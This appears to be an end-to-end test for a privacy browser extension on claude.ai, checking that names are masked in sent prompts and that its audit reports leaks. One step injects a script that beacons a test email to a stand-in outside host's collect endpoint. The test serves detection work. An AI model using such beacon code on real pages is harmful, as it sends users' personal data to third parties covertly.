/**
 * P8.6: the assisted live checks end to end on the claude.ai copy. The
 * panel (live-check.html, development builds) arms the site's tab; a step
 * sent from the tab is checked from what the extension saw; a request that
 * goes out carrying a run value is found by the net's audit and counted on
 * the panel, without being blocked.
 */
import type { Page } from 'puppeteer-core';
import { CLAUDE, waitFor } from '../support/browser.ts';
import { OTHER_HOST } from '../support/site.ts';
import { assert, withTabs, type Check } from './common.ts';

const statusText = (panel: Page): Promise<string> =>
  panel.$eval('header p:last-of-type', (el) => el.textContent);

export const assistedChecks: readonly Check[] = [
  {
    id: 'assisted-mode',
    title:
      "assisted live checks: the panel arms the claude.ai tab, a step sent by hand is checked from the extension's own logs and sent text (pass), and a request carrying a run value is reported by the net's audit (not blocked)",
    phase: 'P8.6',
    run: (h) =>
      withTabs(async (track) => {
        const tab = track(await h.openTab(undefined, CLAUDE));
        const panel = track(await h.browser.newPage());
        await panel.goto(
          `chrome-extension://${h.extensionId()}/live-check.html?site=claude`,
          { waitUntil: 'load' },
        );
        await waitFor(
          async () =>
            (await statusText(panel)).startsWith('1 claude.ai tab(s) armed'),
          20_000,
          'the tab armed',
        );
        // consistent-stand-ins, step 1: the reference with the run's person.
        const copy = await panel.$$eval('pre', (pres) =>
          pres.map((pre) => pre.textContent),
        );
        const reference = copy[0] ?? '';
        assert(
          reference.startsWith('PV-LIVE: Write a reference for '),
          'the first step has no reference to send',
        );
        // A tab in the background gets no frames: clicks there would hang.
        await panel.bringToFront();
        const [start] = await panel.$$('button');
        if (!start) throw new Error('no Start button');
        await start.click();
        const sent = await tab.send(reference, { newChat: true });
        const person =
          /reference for (\S+ \S+), who/u.exec(reference)?.[1] ?? '';
        assert(!sent.received.includes(person), 'the person went out unmasked');
        await panel.bringToFront();
        const buttons = await panel.$$('button');
        const check = buttons[1];
        if (!check) throw new Error('no Check button');
        await check.click();
        const verdict = await waitFor(
          async () => {
            const lines = await panel.$$eval('section p', (ps) =>
              ps.map((p) => p.textContent),
            );
            return (
              lines.find((line) => /^(pass|fail|not-run)/.test(line)) ?? null
            );
          },
          10_000,
          'the step verdict',
        );
        assert(verdict.startsWith('pass'), `the step was judged: ${verdict}`);
        // A run value the extension never masked, sent to another site by
        // the page: tier 2 does not know it, the audit does.
        const draft =
          copy.find((text) => text.startsWith('PV-LIVE: Notes for ')) ?? '';
        const email = draft.replace('PV-LIVE: Notes for ', '');
        assert(email.includes('@example.org'), 'no run email in the steps');
        // A beacon from the page's own script (through the net's wrappers):
        // no CORS step to fail, and a transport the audit covers.
        await tab.front();
        const queued = await tab.page.evaluate(
          (url: string, body: string) => navigator.sendBeacon(url, body),
          `https://${OTHER_HOST}/collect`,
          JSON.stringify({ note: `mail ${email}` }),
        );
        assert(queued, 'the audit stopped the beacon');
        await waitFor(
          async () => (await statusText(panel)).includes('· 1 leak(s) seen'),
          10_000,
          'the leak on the panel',
        );
        return undefined;
      }),
  },
];
